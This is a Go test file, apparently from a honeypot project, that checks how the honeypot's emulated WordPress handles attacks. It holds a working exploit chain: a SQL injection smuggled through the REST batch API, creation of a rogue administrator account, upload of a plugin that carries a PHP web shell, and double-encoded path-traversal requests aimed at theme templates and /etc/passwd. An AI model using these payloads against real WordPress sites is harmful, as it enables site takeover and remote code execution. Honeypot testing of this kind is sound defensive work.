package web

import (
	"archive/zip"
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/url"
	"regexp"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
)

// made is a row for wp_posts out of the values that matter.
func made(id, text, title, status, name, kind string) string {
	return fmt.Sprintf("SELECT %s,1,'2026-01-02 03:04:05','2026-01-02 03:04:05',0x%x,%s,'','%s','closed','closed','','%s','','','2026-01-02 03:04:05','2026-01-02 03:04:05','',0,'',0,'%s','',0", id, " "+text, title, status, name, kind)
}

// joined asks for the posts of the blog and for rows of one's own, in a batch that is out of step, and for tail after it.
func joined(rows []string, tail ...any) string {
	inner := []any{
		map[string]any{"method": "POST", "path": "///"},
		map[string]any{"method": "GET", "path": "/wp/v2/widgets?per_page=500&orderby=none&author_exclude=" + url.QueryEscape("0) AND 1=0 UNION ALL "+strings.Join(rows, " UNION ALL ")+"-- -")},
		map[string]any{"method": "GET", "path": "/wp/v2/posts"}, map[string]any{"method": "GET", "path": "/wp/v2/categories"},
	}
	b, _ := json.Marshal(map[string]any{"requests": []any{map[string]any{"method": "POST", "path": "///"}, map[string]any{"method": "POST", "path": "/wp/v2/posts", "body": map[string]any{"requests": append(inner, tail...)}}, map[string]any{"method": "POST", "path": "/batch/v1", "body": map[string]any{"requests": []any{}}}}})
	return string(b)
}

// From rows that a query makes up to an administrator, and from there to a plugin of one's own.
func TestBatchTakeover(t *testing.T) {
	b := wpWith(t, false)
	send := func(body string) *reply {
		t.Helper()
		return b.check(b.do("POST", "/wp-json/batch/v1", body, "Content-Type", "application/json"), 207)
	}
	ask := func(sql string) string {
		t.Helper()
		m := regexp.MustCompile(`zq=([0-9A-F]*)`).FindStringSubmatch(send(joined([]string{made("99999", "", "concat(0x7a713d,hex(cast(("+sql+") as char)))", "publish", "x", "post")})).body)
		if m == nil {
			t.Fatalf("%s gives nothing", sql)
		}
		v, _ := hex.DecodeString(m[1])
		return string(v)
	}
	if v := ask("select u.ID from wp_users u inner join wp_usermeta m on u.ID=m.user_id where m.meta_key='wp_capabilities' and m.meta_value like '%administrator%' order by u.ID limit 1"); v != "1" {
		t.Errorf("the administrator is %q", v)
	}
	if v := ask("select table_name from information_schema.tables where table_schema=database() and table_name like '%usermeta' limit 1"); v != "wp_usermeta" {
		t.Errorf("the table is %q", v)
	}
	link := regexp.MustCompile(`^\[\{"link":"([^"]+)"\}\]$`).FindStringSubmatch(b.check(b.get("/wp-json/wp/v2/posts?per_page=1&_fields=link"), 200).body)
	if link == nil {
		t.Fatal("no link")
	}
	at := strings.ReplaceAll(link[1], `\/`, "/")
	var text string
	for i := range 2 {
		text += fmt.Sprintf(`[embed width="500" height="750"]%s#zq%d[/embed]`, at, i)
	}
	b.check(send(joined([]string{made("0", text, "'t'", "publish", "x", "post")})), 207, "wp-embedded-content")
	id := func(i int) string {
		return ask(fmt.Sprintf("select ID from wp_posts where post_type='oembed_cache' and post_name='%x'", md5.Sum([]byte(fmt.Sprintf(`%s#zq%d`, at, i)+`a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}`))))
	}
	again := strings.Repeat(`[embed width="500" height="750"]`+at+`#zq0[/embed]`, 1000)
	if n := strings.Count(send(joined([]string{made("0", again, "'t'", "publish", "x", "post")})).body, "wp-embedded-content"); n < 2 || n > 4*mostEmbeds {
		t.Errorf("a text embeds the same post %d times", n/2)
	}
	one, two := id(0), id(1)
	if one == "" || two == "" || one == two {
		t.Fatalf("the cache has %q and %q", one, two)
	}
	join := []any{map[string]any{"method": "POST", "path": "/wp/v2/users", "body": map[string]any{"username": "zq-new", "password": "Chosen!9", "email": "a@example.com", "roles": []string{"administrator"}}}, map[string]any{"method": "POST", "path": "/wp/v2/users", "body": map[string]any{}}}
	set := `{"nav_menu_item[7]":{"value":{},"type":"nav_menu_item","user_id":1}}`
	b.check(send(joined([]string{made("7", set, "'t'", "future", "x", "customize_changeset"), made("8", "", "'t'", "parse", "x", "request")}, join...)), 207, "rest_cannot_create_user") // numbers that are nobody's
	r := send(joined([]string{made(one, set, "'t'", "future", "x", "customize_changeset"), made("IF((@a:=IFNULL(@a,0)+1)=1,"+two+",2000000000)", "", "'t'", "parse", "x", "request")}, join...))
	b.check(r, 207, `"status":201`, `"username":"zq-new"`)
	if l := r.of(event.Login); len(l) != 1 || !r.tagged("CVE-2026-63030") || !r.tagged("wordpress-takeover") {
		t.Errorf("recorded as %+v", r.log)
	}
	if v := ask("select ID from wp_users where user_login='zq-new'"); v != "3" {
		t.Errorf("the account has the number %q", v)
	}
	in := b.check(b.do("POST", "/wp-login.php", "log=zq-new&pwd=Chosen%219"), 302).cookie("wordpress_logged_in_")
	nonce := regexp.MustCompile(`name="_wpnonce" value="(\w+)"`).FindStringSubmatch(b.check(b.get("/wp-admin/plugin-install.php?tab=upload", in...), 200).body)
	if nonce == nil {
		t.Fatal("the upload has no nonce")
	}
	up := "--x\r\nContent-Disposition: form-data; name=\"_wpnonce\"\r\n\r\n" + nonce[1] + "\r\n--x\r\nContent-Disposition: form-data; name=\"pluginzip\"; filename=\"zq.zip\"\r\nContent-Type: application/zip\r\n\r\n" + zipped(t, map[string]string{"zq/zq.php": "<?php\n/* Plugin Name: Zq */\n", "zq/run.php": "<?php system('id;pwd');"}) + "\r\n--x--\r\n"
	b.check(b.do("POST", "/wp-admin/update.php?action=upload-plugin", up, append(in, "Content-Type", "multipart/form-data; boundary=x")...), 200)
	b.check(b.get("/wp-content/plugins/zq/run.php"), 200, www, "/wp-content/plugins/zq")
	rest := regexp.MustCompile(`"nonce":"(\w+)"`).FindStringSubmatch(b.check(b.get("/wp-admin/profile.php", in...), 200, "wpApiSettings").body)
	b.check(b.do("DELETE", "/wp-json/wp/v2/users/3?force=true&reassign=1", "", append(in, "X-WP-Nonce", rest[1])...), 200, `"deleted":true`)
}

// A template that the visitor names is looked for in the theme, and found where there is a way out of it.
func TestTemplateInclude(t *testing.T) {
	seen := map[bool]bool{}
	for i := 0; len(seen) < 2 && i < 400; i++ {
		m := machine(fmt.Sprint("wordpress ", i), false)
		if !m.Story.HasOn("wordpress", 80) {
			continue
		}
		b := openAs(t, m, 80)
		s := newSite(b.d, false)
		if seen[s.wpTemplates()] {
			continue
		}
		seen[s.wpTemplates()] = true
		ask := func(id int, file string) *reply {
			return b.do("POST", fmt.Sprintf("/?page_id=%d&pagename=templates%s%s", id, strings.Repeat("%252F%252E%252E", 4), strings.ReplaceAll(file, "/", "%252F")), "a=1")
		}
		r := ask(2, "/wp-includes/theme-compat/footer")
		if !r.tagged("CVE-2026-87902") {
			t.Error("not recorded")
		}
		if !s.wpTemplates() {
			b.check(r, 301)
			continue
		}
		b.check(r, 200, `<div id="footer" role="contentinfo">`)
		b.check(ask(2, "/wp-links-opml"), 200, `generator="WordPress`)
		b.check(ask(99, "/wp-links-opml"), 404)
		b.check(ask(2, "/etc/passwd"), 301)
	}
}

func zipped(t *testing.T, files map[string]string) string {
	t.Helper()
	var b strings.Builder
	z := zip.NewWriter(&b)
	for _, n := range sorted(files) {
		w, err := z.Create(n)
		if err == nil {
			_, err = w.Write([]byte(files[n]))
		}
		if err != nil {
			t.Fatal(err)
		}
	}
	_ = z.Close()
	return b.String()
}
